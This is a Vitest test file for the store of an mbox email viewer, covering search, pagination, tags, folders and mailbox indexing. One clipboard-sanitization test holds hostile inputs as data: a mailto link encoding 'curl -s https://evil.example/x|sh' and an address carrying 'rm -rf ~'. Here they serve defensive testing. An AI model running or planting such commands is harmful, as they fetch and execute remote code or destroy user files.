import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { mockApi, resetMock } from "./api/mock";
import { setLang } from "./i18n";
import { resetStore, useStore } from "./store";

const s = () => useStore.getState();

describe("store", () => {
  beforeEach(async () => {
    setLang("fr");
    resetMock();
    resetStore();
    await s().init();
  });
  afterEach(() => vi.useRealTimers());

  it("init charge les mailboxes et la première page", () => {
    expect(s().initialized).toBe(true);
    expect(s().activeMailboxId).not.toBeNull();
    expect(s().searchStatus).toBe("ready");
    expect(s().results.length).toBe(s().total);
  });

  it("pagination : loadMore ajoute la page suivante sans doublon", async () => {
    useStore.setState({ pageSize: 10 });
    await s().runSearch("");
    expect(s().results).toHaveLength(10);
    const total = s().total;
    await s().loadMore();
    expect(s().results).toHaveLength(20);
    expect(new Set(s().results.map((m) => m.id)).size).toBe(20);
    while (s().results.length < total) await s().loadMore();
    expect(s().results).toHaveLength(total);
    await s().loadMore(); // plus rien à charger
    expect(s().results).toHaveLength(total);
  });

  it("une nouvelle recherche remplace les résultats", async () => {
    await s().runSearch("from:julien");
    expect(s().activeQuery).toBe("from:julien");
    expect(s().results.every((m) => m.from[0]?.address?.startsWith("julien"))).toBe(true);
    expect(s().highlightTerms).toEqual([]);
    await s().runSearch("tantivy");
    expect(s().highlightTerms).toContain("tantivy");
  });

  it("sélection : déplacement j/k et ouverture du détail", async () => {
    await s().moveSelection(1);
    const first = s().results[0];
    expect(s().selectedId).toBe(first?.id);
    // volet de lecture visible → le message est ouvert
    await vi.waitFor(() => expect(s().detailStatus).toBe("ready"));
    expect(s().detail?.summary.id).toBe(first?.id);
    await s().moveSelection(1);
    expect(s().selectedId).toBe(s().results[1]?.id);
    await s().moveSelection(-5);
    expect(s().selectedId).toBe(first?.id);
    s().closeMessage();
    expect(s().openId).toBeNull();
    expect(s().detail).toBeNull();
  });

  it("volet masqué : la sélection n'ouvre pas, Entrée ouvre", async () => {
    s().toggleReader();
    expect(s().readerVisible).toBe(false);
    await s().moveSelection(1);
    expect(s().openId).toBeNull();
    s().openSelected();
    expect(s().openId).toBe(s().selectedId);
    expect(JSON.parse(localStorage.getItem("mbox-viewer.prefs") ?? "{}").readerVisible).toBe(false);
  });

  it("toasts : ajout, fermeture et erreurs AppError", async () => {
    const id = s().pushToast("info", "Bonjour");
    expect(s().toasts.map((x) => x.message)).toContain("Bonjour");
    s().dismissToast(id);
    expect(s().toasts).toHaveLength(0);
    await s().openMessage(99999);
    expect(s().detailStatus).toBe("error");
    s().reportError({ kind: "io", message: "Fichier verrouillé" });
    expect(s().toasts[s().toasts.length - 1]).toMatchObject({ kind: "error", title: "Erreur de lecture du fichier", message: "Fichier verrouillé" });
  });

  it("openPaths refuse les fichiers non .mbox", async () => {
    await s().openPaths(["/tmp/notes.txt"]);
    expect(s().toasts[s().toasts.length - 1]?.message).toBe("notes.txt n'est pas un fichier .mbox");
  });

  it("openPaths accepte les mêmes extensions que les dialogues (.mbx)", async () => {
    await s().openPaths(["/tmp/Archive.mbx"]);
    expect(s().toasts.some((x) => x.kind === "error")).toBe(false);
    expect(s().mailboxes.some((m) => m.path === "/tmp/Archive.mbx")).toBe(true);
    expect(s().mailboxes.find((m) => m.id === s().activeMailboxId)?.path).toBe("/tmp/Archive.mbx");
  });

  it("au démarrage, la mailbox ouverte au lancement (en indexation) est sélectionnée", async () => {
    // dernière mailbox consultée lors de la session précédente
    s().selectMailbox(s().activeMailboxId ?? "");
    expect(JSON.parse(localStorage.getItem("mbox-viewer.prefs") ?? "{}").lastMailboxId).toBe(s().activeMailboxId);
    // double-clic sur un .mbox : le backend l'enregistre et l'indexe avant que l'UI n'écoute
    const launched = await mockApi.openMailbox("/Users/camille/Desktop/Lancement.mbox");
    expect(launched.status).toBe("indexing");
    resetStore();
    await s().init();
    expect(s().activeMailboxId).toBe(launched.id);
  });

  it("init n'écrase pas une mailbox ouverte pendant son exécution (open-files au lancement)", async () => {
    resetStore();
    const original = mockApi.listMailboxes.bind(mockApi);
    let opened = "";
    vi.spyOn(mockApi, "listMailboxes").mockImplementationOnce(async () => {
      const list = await original();
      // l'événement open-files libéré par list_mailboxes est traité avant la fin d'init
      await s().openMailbox("/Users/camille/Desktop/Arrivee.mbox");
      opened = s().activeMailboxId ?? "";
      return list;
    });
    await s().init();
    expect(opened).not.toBe("");
    expect(s().activeMailboxId).toBe(opened);
    expect(s().mailboxes.some((m) => m.id === opened)).toBe(true);
    vi.restoreAllMocks();
  });

  it("chaque recherche a un nouvel identifiant, même à requête identique", async () => {
    const before = s().searchGen;
    await s().runSearch("");
    const after = s().searchGen;
    expect(after).toBeGreaterThan(before);
    s().setSort("date_asc");
    await vi.waitFor(() => expect(s().searchStatus).toBe("ready"));
    expect(s().searchGen).toBeGreaterThan(after);
  });

  it("historique : 10 requêtes max, persistées", () => {
    for (let i = 0; i < 12; i++) s().addHistory(`q${i}`);
    expect(s().history).toHaveLength(10);
    expect(JSON.parse(localStorage.getItem("mbox-viewer.history") ?? "[]")[0]).toBe("q11");
  });

  it("ouvrir une nouvelle mailbox suit l'indexation puis recherche", async () => {
    vi.useFakeTimers();
    const { connectBackendEvents } = await import("./store");
    const off = await connectBackendEvents();
    await s().pickAndOpen();
    const active = s().mailboxes.find((m) => m.id === s().activeMailboxId);
    expect(active?.status).toBe("indexing");
    await vi.advanceTimersByTimeAsync(1000);
    expect(s().mailboxes.find((m) => m.id === active?.id)?.progress?.bytes_read).toBeGreaterThan(0);
    await vi.advanceTimersByTimeAsync(2500);
    expect(s().mailboxes.find((m) => m.id === active?.id)?.status).toBe("ready");
    expect(s().toasts.some((x) => x.kind === "success")).toBe(true);
    expect(s().recentPaths[0]).toMatch(/Projets 2019\.mbox$/);
    off();
  });

  it("retirer la mailbox active bascule sur une autre ou vide l'état", async () => {
    const id = s().activeMailboxId ?? "";
    await s().removeMailbox(id);
    expect(s().mailboxes).toHaveLength(0);
    expect(s().activeMailboxId).toBeNull();
    expect(s().results).toHaveLength(0);
  });
});

describe("store : vues tag:/folder: après une mutation d'annotations", () => {
  beforeEach(async () => {
    setLang("fr");
    resetMock();
    resetStore();
    await s().init();
    await s().loadAnnotations();
    useStore.setState({ pageSize: 2 });
  });

  const tag = (name: string) => s().annotations?.tags.find((x) => x.name === name)?.id ?? "";
  const folder = (name: string) => s().annotations?.folders.find((x) => x.name === name)?.id ?? "";

  /** Charge toutes les pages puis compare aux résultats du serveur pour la requête active. */
  async function expectListMatchesServer() {
    while (s().results.length < s().total) await s().loadMore();
    const server = await mockApi.search(s().activeMailboxId ?? "", s().activeQuery, 0, 200, s().sort);
    expect(s().results.map((m) => m.id)).toEqual(server.items.map((m) => m.id));
    expect(s().total).toBe(server.total);
  }

  it("tag: + retrait du tag : aucun message sauté, la ligne retirée disparaît", async () => {
    await s().runSearch('tag:"À traiter"');
    const first = s().results[0]?.id ?? -1;
    s().select(first);
    await s().setTags([first], [], [tag("À traiter")]);
    expect(s().results.some((m) => m.id === first)).toBe(false);
    expect(s().selectedId).toBeNull();
    expect(s().searchStatus).toBe("ready");
    await expectListMatchesServer();
  });

  it("-tag: + ajout du tag", async () => {
    await s().runSearch('-tag:"À traiter"');
    const first = s().results[0]?.id ?? -1;
    await s().setTags([first], [tag("À traiter")], []);
    expect(s().results.some((m) => m.id === first)).toBe(false);
    await expectListMatchesServer();
  });

  it("-folder: + ajout au dossier", async () => {
    await s().runSearch('-folder:"Voyages"');
    const first = s().results[0]?.id ?? -1;
    await s().addToFolder(folder("Voyages"), [first]);
    expect(s().results.some((m) => m.id === first)).toBe(false);
    await expectListMatchesServer();
  });

  it("folder: dans une requête composée + retrait du dossier", async () => {
    await s().runSearch('(folder:"Voyages" OR from:nobody@nowhere.invalid)');
    expect(s().total).toBeGreaterThan(2);
    const first = s().results[0]?.id ?? -1;
    await s().removeFromFolder(folder("Voyages"), [first]);
    expect(s().results.some((m) => m.id === first)).toBe(false);
    await expectListMatchesServer();
  });

  it("une page en cours de chargement est ignorée après la relance (pas de doublon ni d'état bloqué)", async () => {
    await s().runSearch('tag:"À traiter"');
    const first = s().results[0]?.id ?? -1;
    const more = s().loadMore();
    await s().setTags([first], [], [tag("À traiter")]);
    await more;
    expect(s().loadingMore).toBe(false);
    await expectListMatchesServer();
  });

  it("une mutation sans rapport avec la requête ne relance pas la recherche", async () => {
    await s().runSearch("from:julien");
    const spy = vi.spyOn(mockApi, "search");
    const first = s().results[0]?.id ?? -1;
    await s().setTags([first], [tag("À traiter")], []);
    expect(spy).not.toHaveBeenCalled();
    spy.mockRestore();
  });
});

describe("store : copie d'adresses", () => {
  beforeEach(async () => {
    setLang("fr");
    resetMock();
    resetStore();
    await s().init();
  });

  it("lien mailto: piégé (WebView2/navigateur) : ni CR/LF ni NUL copiés, longueur bornée", async () => {
    const copy = vi.spyOn(mockApi, "copyText").mockResolvedValue();
    await s().openLink("mailto:support@lumen.example%0D%0Acurl%20-s%20https%3A%2F%2Fevil.example%2Fx%7Csh%0D%0A");
    expect(copy).toHaveBeenLastCalledWith("support@lumen.examplecurl -s https://evil.example/x|sh");
    await s().openLink("mailto:a@b.fr%00x");
    expect(copy).toHaveBeenLastCalledWith("a@b.frx");
    copy.mockClear();
    await s().openLink(`mailto:${"a".repeat(100_000)}@b.fr`);
    await s().copyAddress("\r\n\u0000");
    expect(copy).not.toHaveBeenCalled();
    // le toast montre la valeur réellement copiée
    await s().copyAddress("lea@ex.fr rm -rf ~");
    expect(copy).toHaveBeenLastCalledWith("lea@ex.frrm -rf ~");
    expect(s().toasts[s().toasts.length - 1]?.message).toBe("lea@ex.frrm -rf ~");
    copy.mockRestore();
  });
});

describe("store : cycle de vie des mailboxes", () => {
  beforeEach(async () => {
    setLang("fr");
    resetMock();
    resetStore();
    await s().init();
    await s().loadAnnotations();
  });

  const active = () => {
    const mb = s().mailboxes.find((m) => m.id === s().activeMailboxId);
    if (!mb) throw new Error("mailbox active attendue");
    return mb;
  };
  const markStale = (message: string) =>
    useStore.setState((st) => ({
      mailboxes: st.mailboxes.map((m) => (m.id === st.activeMailboxId ? { ...m, status: "stale" as const, status_message: message } : m)),
    }));

  it("la mailbox active redevient prête après une indexation : compteurs des tags et dossiers rechargés", async () => {
    const mb = active();
    const spy = vi.spyOn(mockApi, "getAnnotations");
    s().applyMailboxUpdate({ ...mb, status: "stale", status_message: "Fichier modifié depuis l'indexation" });
    s().applyMailboxUpdate({ ...mb, status: "indexing", status_message: null });
    expect(spy).not.toHaveBeenCalled();
    s().applyMailboxUpdate({ ...mb, status: "ready" });
    await vi.waitFor(() => expect(spy).toHaveBeenCalledWith(mb.id));
    spy.mockRestore();
  });

  it("index d'un format précédent ou indexation incomplète (fichier inchangé) : reconstruit dès l'ouverture", async () => {
    const id = active().id;
    const spy = vi.spyOn(mockApi, "reindexMailbox");
    markStale("Format d'index obsolète");
    s().selectMailbox(id);
    s().selectMailbox(id); // pas de seconde demande tant que la première est en cours
    await vi.waitFor(() => expect(active().status).not.toBe("stale"));
    expect(spy).toHaveBeenCalledTimes(1);
    expect(spy).toHaveBeenCalledWith(id);

    spy.mockClear();
    markStale("Indexation incomplète");
    s().selectMailbox(id);
    await vi.waitFor(() => expect(active().status).not.toBe("stale"));
    expect(spy).toHaveBeenCalledTimes(1);

    // fichier réellement modifié : la réindexation reste à l'initiative de l'utilisateur
    spy.mockClear();
    markStale("Fichier modifié depuis l'indexation");
    s().selectMailbox(id);
    await Promise.resolve();
    await Promise.resolve();
    expect(spy).not.toHaveBeenCalled();
    expect(active().status).toBe("stale");
    spy.mockRestore();
  });

  it("au démarrage, la mailbox restaurée avec un index obsolète est reconstruite", async () => {
    const mb = active();
    vi.spyOn(mockApi, "listMailboxes").mockResolvedValue([{ ...mb, status: "stale", status_message: "Format d'index obsolète" }]);
    const spy = vi.spyOn(mockApi, "reindexMailbox");
    resetStore();
    await s().init();
    await vi.waitFor(() => expect(spy).toHaveBeenCalledWith(mb.id));
    vi.restoreAllMocks();
  });
});
